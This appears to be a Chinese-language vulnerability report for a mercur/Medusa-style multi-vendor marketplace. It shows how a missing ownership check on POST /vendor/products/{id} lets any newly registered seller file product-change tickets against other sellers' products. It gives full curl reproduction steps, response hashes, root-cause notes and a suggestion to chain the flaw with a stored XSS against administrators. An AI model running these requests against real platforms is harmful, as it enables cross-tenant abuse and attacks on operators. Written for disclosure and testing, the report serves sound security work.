# aiprimego / mercur 系：POST /vendor/products/{任意商品ID} 缺失归属校验，可跨租户创建 product_change 工单

## 一、结论

`POST /vendor/products/{productId}` 只看「商品对卖家可见」，**不看「商品归属于该卖家」**：

- 任意 `pending_approval` 状态的自助注册卖家，携带**自己的** member JWT 与**自己的** `x-seller-id`，即可对**他人商品**创建 `product_change` 审批工单；
- 工单**真实落库**（返回 `202` + `prodch_...`，`status=pending`、`created_by=自己`），可 `preview` 读回 A/B 差异，可 `cancel` 关闭；
- 目标商品的 `updated_at` 保持不变 → 商品本体未被改动，影响集中在该审批工作流与后台运营队列。

白盒根因（同版本源码）：

- `/vendor/products` 路由中间件链只有 `ensureProductVisibleToSeller`；
- `ensureSellerOwnsProduct()` 在全条 `/vendor/products` 路由中**零引用**；
- `validate-no-pending-product-change` 只按 `created_by` 过滤，不按商品归属。

## 二、前置条件

- 目标为 mercur / Medusa 风格多卖家平台（卖家路由 `/vendor/*`，租户键 `x-seller-id`）；
- 一个零成本自注册的 member + 自建 seller（`status=pending_approval` 即可，无需审核通过）；
- 一个**他人**的商品 ID（从公开商品页/店铺页/SKU 链接取得）；
- `curl --noproxy '*'` 直连（走代理会改写响应体，导致 md5 对照失真）。

## 三、复现步骤

### 1) 准备自有凭据

```bash
API='https://api.<host>'
# 注册 member（该平台无验证码/无邮箱验证）
curl -sS --noproxy '*' -X POST "$API/auth/member/emailpass/register" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<own+test@example.com>","password":"<own-pass>"}'
# → 200 {"token":"<member JWT>"}
# 创建自有 seller（或使用既有卖家），拿 x-seller-id
```

### 2) 校验前置：zod strict 先于归属校验

```bash
PID='prod_<他人商品ID>'
curl -sS --noproxy '*' -D hdr1.txt -o b1.txt -X POST "$API/vendor/products/$PID" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SELLER" \
  -H 'Content-Type: application/json' -d '{"zz_probe":1}'
md5sum b1.txt; wc -c b1.txt
```

判据：`400`，`invalid_data`，md5 固定（本例 `d0ce5b1763245f557d04b03aedad491b`）。这说明请求已进入 schema 校验层，**尚未做归属判定**——是后续利用的前提。

### 3) 主判据：空体即可创建变更单

```bash
curl -sS --noproxy '*' -D hdr2.txt -o b2.txt -X POST "$API/vendor/products/$PID" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SELLER" \
  -H 'Content-Type: application/json' -d '{}'
cat b2.txt; md5sum b2.txt
```

判据（本例）：`202` / `563 B` / md5 `0a3970876eaa4b165b518ae1557ec604`，body 含：

```json
{"product_change":{"id":"prodch_01M75T8A160MDBSQ8B7RPFAAE5","status":"pending",
 "created_by":"sel_01M70Q5EKHYT1MF38VZ7PAARAE","actions":[]}}
```

关键：`created_by` 是**自己**的 seller id，但工单对象是**他人商品**。

### 4) preview 读回（确认工单真实可用）

```bash
CH='prodch_<上一步返回的 id>'
curl -sS --noproxy '*' "$API/vendor/products/$PID/preview?change_id=$CH" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SELLER"
```

判据：`200`，返回 A/B（previous / next）结构；空体创建时两侧相同。

### 5) 清理并自证商品未变

```bash
# 记录基线 updated_at
curl -sS --noproxy '*' "$API/vendor/products/$PID" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SELLER" | python3 -c \
  'import json,sys;d=json.load(sys.stdin);print(d["product"]["updated_at"])'

# 取消工单
curl -sS --noproxy '*' -o b3.txt -w '%{http_code} %{size_download}\n' \
  -X POST "$API/vendor/products/$PID/changes/$CH/cancel" \
  -H "Authorization: Bearer $JWT" -H "x-seller-id: $SELLER" -H 'Content-Type: application/json' -d '{}'
cat b3.txt

# 再次读取商品，确认 updated_at 未变
```

判据：cancel → `200` / `614 B` / `status=canceled`；商品 `updated_at` 与基线一致（本例 `2026-10-24T08:33:33.613Z`）。

## 四、判据清单

1. `{"zz_probe":1}` → `400 invalid_data`（zod strict 在归属校验之前）；
2. `{}` → `202` 且返回 `prodch_` 工单号，`created_by` 等于自己的 seller id；
3. preview 接口能读回该工单（证明是真实工作流对象，不是影子响应）；
4. cancel → `200` 且 `status=canceled`（可清理，避免污染运营队列）；
5. 商品 `updated_at` 前后一致（证明商品本体未被改动）；
6. 白盒：`ensureSellerOwnsProduct()` 在 `/vendor/products` 路由中零引用。

## 五、常见失败原因

- **用 pending_approval 卖家直接打写接口**：多数写接口会被审核状态门拦住；本条打的是「创建变更单」，该处**没有**审核状态门，所以能过——不要把「不能直接改商品」误判成「不能创建变更单」。
- **请求体带未知字段**：zod 是 strict，`{"zz_probe":1}` 会 400；用空对象 `{}` 才能落单。这是最容易踩的一步。
- **用错租户头**：必须带 `x-seller-id`（自己的），缺头会落到默认租户或 401。
- **把 202 当失败**：变更单是异步审批模型，`202` 才是正确受理码。
- **忘记 cancel**：会向管理员审批队列塞垃圾工单；验证完必须取消并核对 `updated_at`。
- **走代理**：响应体可能被改写，md5 与字节数对照失真。

## 六、影响边界

坐实：跨租户创建 `product_change` 审批工单（真实落库、可 preview、可 cancel），可向运营后台注入任意数量的待审工单，配合 description 可控字段可进一步做后台社工/存储型攻击（参见同任务 admin diff XSS 条目）。
不坐实：未修改他人商品本体（`updated_at` 未变）、未获得审批通过、未读取他人私有数据。